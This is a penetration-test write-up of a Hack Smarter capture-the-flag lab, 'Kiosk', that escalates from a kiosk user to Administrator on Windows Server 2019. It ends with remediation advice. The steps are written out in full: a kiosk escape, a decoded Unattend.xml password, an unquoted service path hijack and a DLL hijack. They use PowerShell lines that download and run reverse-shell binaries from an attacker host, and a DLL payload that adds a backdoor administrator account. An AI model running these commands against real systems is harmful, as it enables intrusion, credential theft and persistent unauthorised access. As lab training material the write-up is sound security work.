# Hack Smarter Labs — Kiosk (Medium)

**OSCP-style penetration test writeup**

| | |
|---|---|
| **Target** | `10.0.22.253` — `EC2AMAZ-0536LUM` |
| **Operating system** | Windows Server 2019, build `10.0.17763.8755` |
| **Attacker** | `10.200.145.221` (OpenVPN `tun0`) |
| **Date** | 18 December 2026 |
| **Lab** | Hack Smarter — Kiosk (Medium) |
| **Starting credentials (provided)** | `vdiuser : VDI@DH2024!` |
| **Objective** | Retrieve the four flags and demonstrate the full privilege-escalation chain to Administrator |

---

## 1. Executive Summary

The host exposes an IIS default page (80/tcp), SMB (445/tcp), RDP (3389/tcp) and the Darkhaven Remote Access Portal on 8443/tcp. The provided low-privilege VDI account (`vdiuser`) is used to log on to the portal and then to connect to the host with RDP.

The RDP session lands in a locked-down HTA kiosk (`workspace.hta`). The kiosk UI is not a security boundary: its context-menu *View Source* action opens Notepad, and Notepad's standard *Open* dialog address bar will launch an arbitrary executable (`cmd.exe`). A command prompt was obtained and a reverse shell gave a stable `vdiuser` foothold.

Host enumeration found `C:\Windows\Panther\Unattend.xml`, which contained a Base64-encoded (UTF-16LE) AutoLogon password for `svcuser`. With that account, the `DH_KioskMonitor` service was found to have an unquoted binary path and the service directory was fully writable by `svcuser`. Planting a service-aware payload named `DH.exe` at the unquoted path and restarting the service produced code execution as `dh_admin`.

Finally, the per-minute scheduled task `\DarkhavenHealthCheck` (running as **Administrator**) loaded a missing plugin at `C:\DarkhavenTools\logs\dhlog.dll`. The `logs` directory was writable by `dh_admin`, so a malicious `dhlog.dll` was planted. Its `DllMain` payload copied the Administrator desktop flag to a readable location and launched an Administrator reverse shell. All four flags were obtained.

### Flags

| # | Value | Location | Context |
|---|---|---|---|
| 1 | `DH{vd1_unc_p4th_3sc4p3}` | `C:\VDIData\flag1.txt` | `vdiuser` |
| 2 | `DH{unatt3nd_xml_cr3ds}` | `C:\Users\svcuser\Desktop\flag2.txt` | `svcuser` (creds from `Unattend.xml`) |
| 3 | `DH{unqu0t3d_s3rv1c3_pwn3d}` | `C:\Users\dh_admin\Desktop\flag3.txt` | `dh_admin` (unquoted service path) |
| 4 | `DH{dll_h1j4ck_4dm1n_0wn3d}` | `C:\Users\Administrator\Desktop\flag4.txt` | `Administrator` (DLL hijacking) |

### Attack path

```
Provided credentials: vdiuser / VDI@DH2024!
      │
      │  RDP (3389) → Darkhaven HTA kiosk (workspace.hta)
      ▼
Kiosk escape: right-click → View source → Notepad → Ctrl+O →
              Alt+D → C:\Windows\System32\cmd.exe
      │
      ▼
vdiuser shell (reverse shell)  ──►  FLAG 1  C:\VDIData\flag1.txt
      │
      │  C:\Windows\Panther\Unattend.xml (AutoLogon Base64 UTF-16LE)
      │  → svcuser : Svc_DH!2024
      ▼
svcuser shell (Start-Process -Credential)  ──►  FLAG 2  C:\Users\svcuser\Desktop\flag2.txt
      │
      │  DH_KioskMonitor: unquoted path + svcuser Full Control on service dir
      │  Plant DH.exe (service-aware payload) → sc stop / sc start
      ▼
dh_admin shell  ──►  FLAG 3  C:\Users\dh_admin\Desktop\flag3.txt
      │
      │  \DarkhavenHealthCheck runs as Administrator every minute,
      │  loads C:\DarkhavenTools\logs\dhlog.dll (dir writable by dh_admin)
      │  → malicious dhlog.dll → DllMain payload
      ▼
Administrator shell  ──►  FLAG 4  C:\Users\Administrator\Desktop\flag4.txt
```

---

## 2. Enumeration

### 2.1 Port scan

```
$ nmap -Pn -p- --min-rate 5000 -T4 10.0.22.253 -oN nmap_full.txt

PORT     STATE SERVICE
80/tcp   open  http
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
8443/tcp open  https-alt
```

Service / version scan (`nmap_services.txt`):

```
80/tcp   open  http           Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server  Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-0536LUM
| rdp-ntlm-info:
|   Target_Name: EC2AMAZ-0536LUM
|   Product_Version: 10.0.17763
8443/tcp open  ssl/https-alt?
| ssl-cert: Subject: commonName=darkhaven-vdi.corp
| Subject Alternative Name: DNS:darkhaven-vdi.corp, DNS:localhost, DNS:10.0.24.188
| tls-alpn: h2, http/1.1

Host script results:
| smb2-security-mode:
|   3.1.1: Message signing enabled but not required
```

- 80/tcp: default IIS Windows Server page.
- 8443/tcp: TLS portal; a request to `/` returns `302 → login.asp`.
- `https://10.0.22.253:8443/robots.txt`:

```
User-agent: *
Disallow: /portal.asp
Disallow: /admin/
Disallow: /api/
```

### 2.2 VDI portal

`GET https://10.0.22.253:8443/login.asp` presents a form:

```html
<form method="POST" action="login.asp" autocomplete="off">
  <input type="text" name="username" placeholder="corporate\username" />
  <input type="password" name="password" placeholder="Password" />
```

Authenticating with the provided account (`vdiuser : VDI@DH2024!`) returns `302 → portal.asp`. The authenticated dashboard (`portal_authenticated.html`) discloses the RDP connection details:

```
Host:      10.0.22.253
RDP Port:  3389
Username:  vdiuser
Password:  VDI@DH2024!
Domain:    WORKGROUP
Hint:      xfreerdp3 /v:10.0.22.253 /u:vdiuser /p:'VDI@DH2024!' /sec:rdp /cert-ignore
```

### 2.3 RDP — the kiosk

```
$ xfreerdp3 /v:10.0.22.253 /u:vdiuser /p:'VDI@DH2024!' /cert:ignore /size:1280x800
```

After logon, the desktop is locked to a custom HTA application (`workspace.hta`). The only visible navigation is `Home / My Files / Applications / Settings`, and VBScript error dialogs pop up at start. Starting the RDP client with `/shell:C:\Windows\System32\cmd.exe` was still overridden by the kiosk configuration — the HTA is launched as the shell.

---

## 3. Initial Access — Kiosk escape (`vdiuser`)

The kiosk is a UI restriction, not an OS-level restriction. Its right-click context menu exposes the browser's *View source* function, which opens the page source in Notepad. Notepad's standard *Open* dialog is an Explorer common dialog with an address bar, which accepts an executable path.

### 3.1 Kiosk breakout

1. Dismiss the script error dialog.
2. Right-click inside the kiosk page → **View source**. This opens `workspace.hta - Notepad` (screenshot `screens/r2_viewsource.png`).
3. In Notepad press **Ctrl+O** to open the file dialog.
4. Press **Alt+D** to focus the address bar, type `C:\Windows\System32\cmd.exe` and press **Enter**.
5. A command prompt opens (`screens/r2_cmd_ready.png`).

> Note: typing the executable path in the *File name* field and pressing Enter only closes the dialog. It is the address-bar (`Alt+D`) path that causes Windows to execute the file.

### 3.2 Reverse shell as `vdiuser`

A small compiled reverse shell (`s.exe`, C, 15,872 bytes) was served from an HTTP server on `10.200.145.221:8080` and downloaded from the `cmd.exe` window:

```cmd
powershell -NoP -C "iwr http://10.200.145.221:8080/s.exe -OutFile C:\Users\Public\s.exe; C:\Users\Public\s.exe"
```

`nc -lvnp 4444` received the connection:

```
Connection received on 10.0.22.253 49764
Microsoft Windows [Version 10.0.17763.8755]

C:\Windows\System32> whoami
ec2amaz-0536lum\vdiuser
```

### 3.3 Flag 1

```
C:\Windows\System32> type C:\VDIData\flag1.txt
DH{vd1_unc_p4th_3sc4p3}
```

`C:\VDIData` also holds `IT_Policy_v2.txt`, `Network_Map.txt` and `Q3_Report.txt` (72 bytes each — decoys).

---

## 4. Privilege Escalation — `vdiuser` → `svcuser` (Unattend.xml)

### 4.1 Discovery

Windows deployment files left in `C:\Windows\Panther\` are readable by standard users. `Unattend.xml` contains the AutoLogon credentials:

```xml
<AutoLogon>
    <Password>
        <Value>UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==</Value>
        <PlainText>false</PlainText>
    </Password>
    <Enabled>true</Enabled>
    <Username>svcuser</Username>
</AutoLogon>
<LocalAccounts>
    <LocalAccount wcm:action="add">
        <Password>
            <Value>UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==</Value>
            <PlainText>false</PlainText>
        </Password>
        <n>svcuser</n>
        <Group>Users</Group>
    </LocalAccount>
</LocalAccounts>
```

The `Value` is Base64 of the UTF-16LE password, not encryption:

```
Base64: UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==
UTF-16LE decode → Svc_DH!2024
```

### 4.2 Execution as `svcuser`

Instead of opening a second RDP session, the known password was used to launch a second reverse shell under the `svcuser` token from the existing `vdiuser` command prompt:

```powershell
powershell -NoP -C "$p=ConvertTo-SecureString 'Svc_DH!2024' -AsPlainText -Force;
$c=New-Object System.Management.Automation.PSCredential('EC2AMAZ-0536LUM\svcuser',$p);
Start-Process -FilePath 'C:\Users\Public\r4445.exe' -Credential $c -WindowStyle Hidden"
```

`r4445.exe` connected back to `10.200.145.221:4445`:

```
C:\Windows\System32> whoami
ec2amaz-0536lum\svcuser
```

### 4.3 Flag 2

```
C:\Windows\System32> type C:\Users\svcuser\Desktop\flag2.txt
DH{unatt3nd_xml_cr3ds}
```

### 4.4 Additional credential exposure

`C:\KioskData\kiosk.ini` is readable by users and contains plaintext service credentials:

```ini
[ServiceAccount]
username = svc_monitoring
password = M0n1tor@gent#7!
domain   = darkhaven.tech

[Database]
db_server   = sql.ext.darkhaven.local
db_user     = sql_svc
db_password = SqLS3rvic3!
```

These were not needed for the chain but are a separate credential-disclosure finding (and should be rotated).

---

## 5. Privilege Escalation — `svcuser` → `dh_admin` (Unquoted Service Path)

### 5.1 Service discovery

```
C:\Windows\System32> sc qc DH_KioskMonitor
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: DH_KioskMonitor
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Program Files\Darkhaven Kiosk Services\DH Monitor Service\monitor.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : Darkhaven Kiosk Monitor
        DEPENDENCIES       :
        SERVICE_START_NAME : .\dh_admin
```

```
C:\Windows\System32> sc query DH_KioskMonitor
STATE              : 4  RUNNING
```

The binary path is not quoted and contains spaces. The SCM will attempt, in order:

1. `C:\Program.exe`
2. `C:\Program Files\Darkhaven.exe`
3. `C:\Program Files\Darkhaven Kiosk Services\DH.exe`
4. `C:\Program Files\Darkhaven Kiosk Services\DH Monitor.exe`
5. `C:\Program Files\Darkhaven Kiosk Services\DH Monitor Service\monitor.exe`

### 5.2 Permissions

```
C:\Windows\System32> icacls "C:\Program Files\Darkhaven Kiosk Services"
C:\Program Files\Darkhaven Kiosk Services EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          ...
                                          EC2AMAZ-0536LUM\kioskuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\svcuser:(OI)(CI)(F)
                                          BUILTIN\Administrators:(I)(F)
                                          NT AUTHORITY\SYSTEM:(I)(F)
                                          BUILTIN\Users:(I)(RX)
```

`svcuser` has **Full Control** (`(OI)(CI)(F)`) over the directory; `vdiuser` is explicitly denied write.

### 5.3 Exploitation

A service-aware C payload (`dhsvc.exe`, 16,896 bytes) was compiled. Its `ServiceMain` registers for `DH_KioskMonitor`, reports `SERVICE_RUNNING`, accepts stop/shutdown, and launches `r4446.exe` (a reverse-shell client) as a child process.

From the `svcuser` shell:

```cmd
sc stop DH_KioskMonitor
:: STATE: 1 STOPPED

powershell -NoP -C "iwr http://10.200.145.221:8080/dhsvc.exe -OutFile 'C:\Program Files\Darkhaven Kiosk Services\DH.exe';
iwr http://10.200.145.221:8080/r4446.exe -OutFile 'C:\Program Files\Darkhaven Kiosk Services\r4446.exe'"

sc start DH_KioskMonitor
```

The SCM resolves the unquoted path to `...\Darkhaven Kiosk Services\DH.exe` and starts it under the service account `.\dh_admin` (the `sc start` output showed `START_PENDING`, PID 3500). `dhsvc.exe` starts `r4446.exe`, which connects to `10.200.145.221:4446`:

```
Connection received on 10.0.22.253 49850

C:\Windows\system32> whoami
ec2amaz-0536lum\dh_admin
```

`whoami /priv` for this account includes `SeImpersonatePrivilege` (Enabled), though it was not needed for this chain.

### 5.4 Flag 3

```
C:\Windows\system32> type C:\Users\dh_admin\Desktop\flag3.txt
DH{unqu0t3d_s3rv1c3_pwn3d}
```

---

## 6. Privilege Escalation — `dh_admin` → `Administrator` (DLL Hijacking)

### 6.1 Discovery

```
C:\Windows\system32> dir C:\DarkhavenTools /s

 Directory of C:\DarkhavenTools
03/08/2026  01:17 PM             5,120 DarkhavenHealthCheck.exe
03/08/2026  01:34 PM    <DIR>          logs

 Directory of C:\DarkhavenTools\logs
12/18/2026  06:30 PM            59,838 healthcheck.log
```

```
C:\Windows\system32> icacls C:\DarkhavenTools\logs
C:\DarkhavenTools\logs EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                       EC2AMAZ-0536LUM\svcuser:(OI)(CI)(DENY)(W)
                       NT AUTHORITY\SYSTEM:(OI)(CI)(F)
                       EC2AMAZ-0536LUM\dh_admin:(OI)(CI)(F)
                       BUILTIN\Administrators:(OI)(CI)(F)
```

`healthcheck.log` is updated every minute:

```
[2026-12-18 18:30:15] Health check started
[2026-12-18 18:30:15] Checking for plugin: C:\DarkhavenTools\logs\dhlog.dll
[2026-12-18 18:30:15] Plugin not found, skipping
[2026-12-18 18:30:15] Health check complete
```

The scheduled task definition (queried from the Administrator context later):

```
C:\Windows\system32> schtasks /query /tn \DarkhavenHealthCheck /v /fo list

Folder: \
HostName:                             EC2AMAZ-0536LUM
TaskName:                             \DarkhavenHealthCheck
Task To Run:                          C:\DarkhavenTools\DarkhavenHealthCheck.exe
Scheduled Task State:                 Enabled
Run As User:                          Administrator
Schedule Type:                        One Time Only, Minute
Repeat: Every:                        0 Hour(s), 1 Minute(s)
```

The task runs `C:\DarkhavenTools\DarkhavenHealthCheck.exe` as **Administrator** every minute, and the executable loads `C:\DarkhavenTools\logs\dhlog.dll` — a path writable by `dh_admin`.

### 6.2 Malicious `dhlog.dll`

`dhlog.dll` (13,312 bytes, x64) implements the payload inside `DllMain` on `DLL_PROCESS_ATTACH`:

```c
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        payload();   /* runs in the context of Administrator */
    }
    return TRUE;
}
```

The payload runs:

```
cmd.exe /c copy /y "C:\Users\Administrator\Desktop\flag4.txt" "C:\Users\Public\flag4.txt"
 & icacls "C:\Users\Public\flag4.txt" /grant *S-1-1-0:R
 & net user dhbackup Dhbackup!2024 /add
 & net localgroup Administrators dhbackup /add
 & net localgroup "Remote Desktop Users" dhbackup /add
 & start "" "C:\Users\Public\r4447.exe"
```

`r4447.exe` is an Administrator-bound reverse shell client. The DLL was planted from the `dh_admin` shell:

```cmd
powershell -NoP -C "iwr http://10.200.145.221:8080/r4447.exe -OutFile C:\Users\Public\r4447.exe;
iwr http://10.200.145.221:8080/dhlog.dll -OutFile C:\DarkhavenTools\logs\dhlog.dll"
```

Within 45 seconds, the scheduled task ran the executable, loaded `dhlog.dll` as Administrator and `r4447.exe` connected to `10.200.145.221:4447`:

```
C:\Windows\system32> whoami
ec2amaz-0536lum\administrator

C:\Windows\system32> whoami /groups | findstr /i /C:"Administrators" /C:"High Mandatory"
NT AUTHORITY\Local account and member of Administrators group ... S-1-5-114 ...
BUILTIN\Administrators                                        ... S-1-5-32-544 ...
Mandatory Label\High Mandatory Level                          ... S-1-16-12288 ...
```

### 6.3 Flag 4

```
C:\Windows\system32> type C:\Users\Administrator\Desktop\flag4.txt
DH{dll_h1j4ck_4dm1n_0wn3d}

C:\Windows\system32> type C:\Users\Public\flag4.txt
DH{dll_h1j4ck_4dm1n_0wn3d}
```

### 6.4 Backup Administrator account

The DLL's inline `net user` command used a 13-character password and was rejected by the local password policy (`The password does not meet the password policy requirements`). From the Administrator shell a compliant local administrator was created:

```cmd
net user dhbackup Xk9!mN2#pQ7$wR /add
net localgroup Administrators dhbackup /add
net localgroup "Remote Desktop Users" dhbackup /add
net user dhbackup
```

`net user dhbackup` confirms:

```
Local Group Memberships      *Administrators       *Remote Desktop Users
                             *Users
```

---

## 7. Remediation

### Kiosk / initial access

1. Treat kiosk UI restrictions as UX only. Enforce application control (AppLocker or WDAC) in **default-deny** mode for the kiosk account and block `cmd.exe`, `powershell.exe`, `mshta.exe`, `notepad.exe`, and all unneeded binaries.
2. Prefer Windows Assigned Access / Shell Launcher with a dedicated locked-down account and a custom shell. Disable context menus / View Source in the kiosk application and remove or restrict Explorer common dialogs that can be used to launch executables (`Alt+D` in file dialogs).
3. Do not leave administrative tooling or writable directories on kiosk hosts where standard users can execute binaries.

### Credentials and deployment files

4. Delete `C:\Windows\Panther\Unattend.xml` after imaging. It leaked the `svcuser` AutoLogon password in reversible Base64. If AutoLogon is required, use LAPS / DPAPI-protected credentials and a dedicated low-privileged account.
5. Remove plaintext credentials in `C:\KioskData\kiosk.ini` (`svc_monitoring`, `sql_svc`) and rotate them. Store secrets in Windows Credential Manager, DPAPI or a gMSA.
6. Rotate all exposed passwords (`vdiuser`, `svcuser`, `kioskuser`, and any account referenced by `kiosk.ini`), and use LAPS so every host has unique local-administrator secrets.
7. Review kiosk user ACLs — `vdiuser` being able to read `C:\Windows\Panther` and `C:\KioskData` was not necessary.

### Service and scheduled task

8. Quote every service `ImagePath` that contains spaces, e.g.
   `sc config DH_KioskMonitor binPath= "\"C:\Program Files\Darkhaven Kiosk Services\DH Monitor Service\monitor.exe\""`
9. Remove `svcuser`'s `(OI)(CI)(F)` on `C:\Program Files\Darkhaven Kiosk Services`. Write access to service binaries and their directories should be limited to `SYSTEM` and `Administrators`.
10. Restrict write access to `C:\DarkhavenTools\logs` to `SYSTEM`/`Administrators` only, and enforce a secure DLL search order in `DarkhavenHealthCheck.exe` (`SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32)`, `AddDllDirectory` for the plugin path) with signed plugins.
11. Run `\DarkhavenHealthCheck` under a least-privileged account (not Administrator), and use an admin-only path for the executable and plugins.
12. Remove `SeImpersonatePrivilege` from `dh_admin` if the service does not require it.

### Detection

13. Alert on: creation/modification of service binaries; non-admin stops/starts of `DH_KioskMonitor`; writes to `C:\DarkhavenTools\logs`; new executable files in `Program Files`; unexpected outbound connections; creation of new local administrators; scheduled task changes.

---

## 8. Appendix — Evidence index

All files are in `~/hacksmarter/kiosk`.

| File | Description |
|---|---|
| `flags.txt` | Consolidated list of the four flags |
| `evidence_vdiuser.txt` … `evidence_administrator.txt` | `whoami` + flag output captured in each context (vdiuser, svcuser, dh_admin, Administrator) |
| `flag1_vdiuser.txt` … `flag4_administrator.txt` | Raw flag command output from each shell |
| `nmap_full.txt`, `nmap_services.txt` | Nmap results |
| `portal_authenticated.html` | Authenticated VDI portal dashboard |
| `svc_enum.txt` | `sc qc`/`sc query`, directory listing and `icacls` outputs as `svcuser` |
| `dhadmin_enum.txt` | `C:\DarkhavenTools` enumeration and `healthcheck.log` excerpt |
| `schtasks_darkhaven.txt`, `schtasks_darkhaven_task.txt` | Scheduled task discovery (`\DarkhavenHealthCheck`) |
| `admin_account_verify.txt` | Verification of the created local administrator |
| `screens/r2_viewsource.png` | Notepad opened via View Source (kiosk escape step 1) |
| `screens/r2_cmd_ready.png` | Command prompt opened from the Notepad Open dialog address bar |
| `screens/r2_context.png`, `screens/r2_kiosk.png` | Kiosk interface and context menu |
| `screens/r2_login.png`, `screens/r2_after_profile.png` | RDP logon sequence |
| `rev_shell.c`, `dh_service.c`, `dh_hijack.c` | Payload source code |
| `payloads/dhsvc.exe`, `payloads/dhlog.dll`, `payloads/r4445.exe`, `payloads/r4446.exe`, `payloads/r4447.exe` | Compiled payloads used in this run |
| `www/s.exe` | `vdiuser` reverse shell served over HTTP |

### Appendix B — payload source files

- `rev_shell.c` — Windows reverse shell (winsock → cmd.exe with inherited socket, retry loop; built per port with `-DLPORT=...`).
- `dh_service.c` — service-aware payload for `DH_KioskMonitor` (`ServiceMain`/`Handler`, spawns `r4446.exe`).
- `dh_hijack.c` — `dhlog.dll` with `DllMain` payload (flag copy, account creation attempt, `r4447.exe`).

### Appendix C — timeline (attacker local time, EST)

- 11:01–11:05 — Initial enumeration: full TCP scan, service scan.
- 11:07–11:09 — Portal login as `vdiuser`, RDP session, kiosk escape.
- 12:59 — Lab instance lease expired/stopped (all ports filtered); restarted by the user.
- 13:26 — Target reachable again after restart.
- 13:28 — RDP as `vdiuser`; kiosk escape to `cmd.exe`; `s.exe` reverse shell; **flag 1**.
- 13:29 — `Unattend.xml` decoded; `svcuser` shell via `Start-Process -Credential`; **flag 2**; `sc qc DH_KioskMonitor`.
- 13:30 — Service stopped, `DH.exe` + `r4446.exe` planted, service started; `dh_admin` shell; **flag 3**.
- 13:31 — `dhlog.dll` planted in `C:\DarkhavenTools\logs`; scheduled task executed; Administrator shell; **flag 4**.
- 13:36 — Backup local administrator `dhbackup` created.
